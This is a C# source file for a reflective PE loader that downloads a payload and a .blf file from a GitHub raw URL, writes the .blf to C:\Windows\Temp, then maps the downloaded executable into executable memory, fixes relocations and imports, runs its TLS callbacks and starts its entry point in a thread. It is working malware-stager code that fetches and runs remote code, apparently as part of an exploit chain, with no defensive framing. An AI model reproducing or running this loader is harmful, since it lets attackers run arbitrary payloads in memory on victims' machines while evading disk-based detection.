using System;
using System.Net;
using System.Runtime.InteropServices;

class PELoader
{
    const uint MEM_COMMIT = 0x1000;
    const uint MEM_RESERVE = 0x2000;
    const uint PAGE_EXECUTE_READWRITE = 0x40;

    [DllImport("kernel32", SetLastError = true)]
    static extern IntPtr VirtualAlloc(IntPtr lpAddress, UIntPtr dwSize, uint flAllocationType, uint flProtect);
    [DllImport("kernel32", SetLastError = true, CharSet = CharSet.Ansi)]
    static extern IntPtr LoadLibraryA(string lpFileName);
    [DllImport("kernel32", SetLastError = true, CharSet = CharSet.Ansi)]
    static extern IntPtr GetProcAddress(IntPtr hModule, string lpProcName);
    [DllImport("kernel32", SetLastError = true)]
    static extern IntPtr GetProcAddress(IntPtr hModule, IntPtr ordinal);
    [DllImport("kernel32", SetLastError = true)]
    static extern IntPtr CreateThread(IntPtr lpThreadAttributes, UIntPtr dwStackSize, IntPtr lpStartAddress, IntPtr lpParameter, uint dwCreationFlags, out uint lpThreadId);
    [DllImport("kernel32", SetLastError = true)]
    static extern uint WaitForSingleObject(IntPtr hHandle, uint dwMilliseconds);

    [UnmanagedFunctionPointer(CallingConvention.Winapi)]
    delegate void TlsCallback(ulong hModule, uint reason, ulong reserved);

    static byte[] pe;
    static ulong gBase;
    static long gDelta;

    static void Log(string s)
    {
        try { System.IO.File.AppendAllText(@"C:\Windows\Temp\loader.err", "[" + DateTime.Now.ToString("HH:mm:ss") + "] " + s + "\r\n"); }
        catch { }
    }

    static uint U32(byte[] b, int o) { return BitConverter.ToUInt32(b, o); }
    static ushort U16(byte[] b, int o) { return BitConverter.ToUInt16(b, o); }
    static ulong U64(byte[] b, int o) { return BitConverter.ToUInt64(b, o); }

    static uint M32(ulong a) { return (uint)Marshal.ReadInt32((IntPtr)(long)a); }
    static ushort M16(ulong a) { return (ushort)Marshal.ReadInt16((IntPtr)(long)a); }
    static ulong M64(ulong a) { return (ulong)Marshal.ReadInt64((IntPtr)(long)a); }
    static void W64(ulong a, ulong v) { Marshal.WriteInt64((IntPtr)(long)a, (long)v); }

    static string MStr(ulong a)
    {
        var sb = new System.Text.StringBuilder();
        for (int i = 0; i < 512; i++)
        {
            byte c = Marshal.ReadByte((IntPtr)(long)a);
            if (c == 0) break;
            sb.Append((char)c);
            a++;
        }
        return sb.ToString();
    }

    static void Main()
    {
        try
        {
            ServicePointManager.SecurityProtocol = (SecurityProtocolType)3072;
            using (var wc = new WebClient())
            {
                wc.Headers.Add("User-Agent", "Mozilla/5.0");
                pe = wc.DownloadData("https://raw.githubusercontent.com/mikekommas/nemesiis-assets/main/q10.b64");
            }
            Log("downloaded " + pe.Length);
            using (var wc2 = new WebClient())
            {
                wc2.Headers.Add("User-Agent", "Mozilla/5.0");
                byte[] blf = wc2.DownloadData("https://raw.githubusercontent.com/mikekommas/nemesiis-assets/main/base.blf");
                System.IO.File.WriteAllBytes(@"C:\Windows\Temp\base.blf", blf);
                Log("blf " + blf.Length);
            }
            Map();
        }
        catch (Exception e)
        {
            Log("EXC " + e.ToString());
        }
    }

    static void Map()
    {
        int e_lfanew = (int)U32(pe, 0x3C);
        int nt = e_lfanew;
        int opt = nt + 24;
        ushort magic = U16(pe, opt);
        if (magic != 0x20b) { Log("not PE32+ magic=" + magic.ToString("x")); return; }

        uint entryRva = U32(pe, opt + 16);
        ulong imageBase = U64(pe, opt + 24);
        uint sizeOfImage = U32(pe, opt + 56);
        uint sizeOfHeaders = U32(pe, opt + 60);
        ushort numSections = U16(pe, nt + 6);
        ushort optSize = U16(pe, nt + 20);

        int dd = opt + 112;
        uint relRva = U32(pe, dd + 5 * 8), relSize = U32(pe, dd + 5 * 8 + 4);
        uint impRva = U32(pe, dd + 1 * 8), impSize = U32(pe, dd + 1 * 8 + 4);
        uint tlsRva = U32(pe, dd + 9 * 8), tlsSize = U32(pe, dd + 9 * 8 + 4);

        Log("entry=" + entryRva.ToString("x") + " base=" + imageBase.ToString("x") + " img=" + sizeOfImage + " secs=" + numSections);

        IntPtr mem = VirtualAlloc((IntPtr)(long)imageBase, (UIntPtr)sizeOfImage, MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
        if (mem == IntPtr.Zero)
        {
            mem = VirtualAlloc(IntPtr.Zero, (UIntPtr)sizeOfImage, MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
        }
        if (mem == IntPtr.Zero) { Log("VirtualAlloc failed " + Marshal.GetLastWin32Error()); return; }
        gBase = (ulong)(long)mem;
        gDelta = (long)gBase - (long)imageBase;
        Log("mapped at " + gBase.ToString("x") + " delta=" + gDelta);

        Marshal.Copy(pe, 0, mem, (int)Math.Min(sizeOfHeaders, (uint)pe.Length));

        int secTable = opt + optSize;
        for (int i = 0; i < numSections; i++)
        {
            int s = secTable + i * 40;
            uint vsize = U32(pe, s + 8);
            uint va = U32(pe, s + 12);
            uint rawSize = U32(pe, s + 16);
            uint rawPtr = U32(pe, s + 20);
            uint copy = Math.Min(rawSize, vsize);
            if (copy == 0) continue;
            if ((long)rawPtr + copy > pe.Length) copy = (uint)(pe.Length - rawPtr);
            Marshal.Copy(pe, (int)rawPtr, (IntPtr)(long)(gBase + va), (int)copy);
        }
        Log("sections copied");

        if (gDelta != 0 && relSize > 0)
        {
            ulong p = gBase + relRva;
            ulong end = p + relSize;
            while (p + 8 <= end)
            {
                uint pageRva = M32(p);
                uint blockSize = M32(p + 4);
                if (blockSize < 8) break;
                int count = (int)((blockSize - 8) / 2);
                for (int k = 0; k < count; k++)
                {
                    ushort e = M16(p + 8 + (ulong)(k * 2));
                    int type = e >> 12;
                    int off = e & 0xFFF;
                    if (type == 0) continue;
                    ulong addr = gBase + pageRva + (ulong)off;
                    if (type == 10) { W64(addr, (ulong)((long)M64(addr) + gDelta)); }
                    else if (type == 3) { Marshal.WriteInt32((IntPtr)(long)addr, Marshal.ReadInt32((IntPtr)(long)addr) + (int)gDelta); }
                }
                p += blockSize;
            }
            Log("relocations applied");
        }

        if (impRva != 0)
        {
            ulong desc = gBase + impRva;
            while (true)
            {
                uint oft = M32(desc);
                uint nameRva = M32(desc + 12);
                uint ft = M32(desc + 16);
                if (nameRva == 0 && oft == 0 && ft == 0) break;
                string dll = MStr(gBase + nameRva);
                IntPtr h = LoadLibraryA(dll);
                if (h == IntPtr.Zero) { Log("LoadLibrary fail " + dll); }
                ulong thunk = gBase + (oft != 0 ? oft : ft);
                int j = 0;
                while (true)
                {
                    ulong t = M64(thunk + (ulong)(j * 8));
                    if (t == 0) break;
                    IntPtr fn;
                    if ((t & 0x8000000000000000UL) != 0)
                        fn = GetProcAddress(h, (IntPtr)(long)(t & 0xFFFF));
                    else
                        fn = GetProcAddress(h, MStr(gBase + (uint)t + 2));
                    if (fn == IntPtr.Zero) Log("missing import " + dll + " #" + j + " t=" + t.ToString("x"));
                    if (ft != 0) Marshal.WriteInt64((IntPtr)(long)(gBase + ft + (ulong)(j * 8)), (long)fn);
                    j++;
                }
                desc += 20;
            }
            Log("imports resolved");
        }

        if (tlsRva != 0)
        {
            ulong t = gBase + tlsRva;
            ulong rawStart = M64(t), rawEnd = M64(t + 8), idxAddr = M64(t + 16), cbAddr = M64(t + 24);
            if (gDelta != 0)
            {
                if (rawStart != 0) { rawStart = (ulong)((long)rawStart + gDelta); W64(t, rawStart); }
                if (rawEnd != 0) { rawEnd = (ulong)((long)rawEnd + gDelta); W64(t + 8, rawEnd); }
                if (idxAddr != 0) { idxAddr = (ulong)((long)idxAddr + gDelta); W64(t + 16, idxAddr); }
                if (cbAddr != 0) { cbAddr = (ulong)((long)cbAddr + gDelta); W64(t + 24, cbAddr); }
            }
            if (cbAddr != 0)
            {
                int k = 0;
                while (true)
                {
                    ulong fp = M64(cbAddr + (ulong)(k * 8));
                    if (fp == 0) break;
                    if (gDelta != 0) { fp = (ulong)((long)fp + gDelta); W64(cbAddr + (ulong)(k * 8), fp); }
                    try
                    {
                        var cb = (TlsCallback)Marshal.GetDelegateForFunctionPointer((IntPtr)(long)fp, typeof(TlsCallback));
                        cb(gBase, 1, 0);
                        Log("tls callback " + k + " called");
                    }
                    catch (Exception ex) { Log("tls cb err " + ex.Message); }
                    k++;
                }
            }
        }

        ulong entry = gBase + entryRva;
        uint tid;
        IntPtr th = CreateThread(IntPtr.Zero, UIntPtr.Zero, (IntPtr)(long)entry, IntPtr.Zero, 0, out tid);
        Log("thread=" + th.ToString() + " entry=" + entry.ToString("x"));
        if (th != IntPtr.Zero)
        {
            WaitForSingleObject(th, 240000);
            Log("thread finished");
        }
        else
        {
            Log("CreateThread failed " + Marshal.GetLastWin32Error());
        }
    }
}
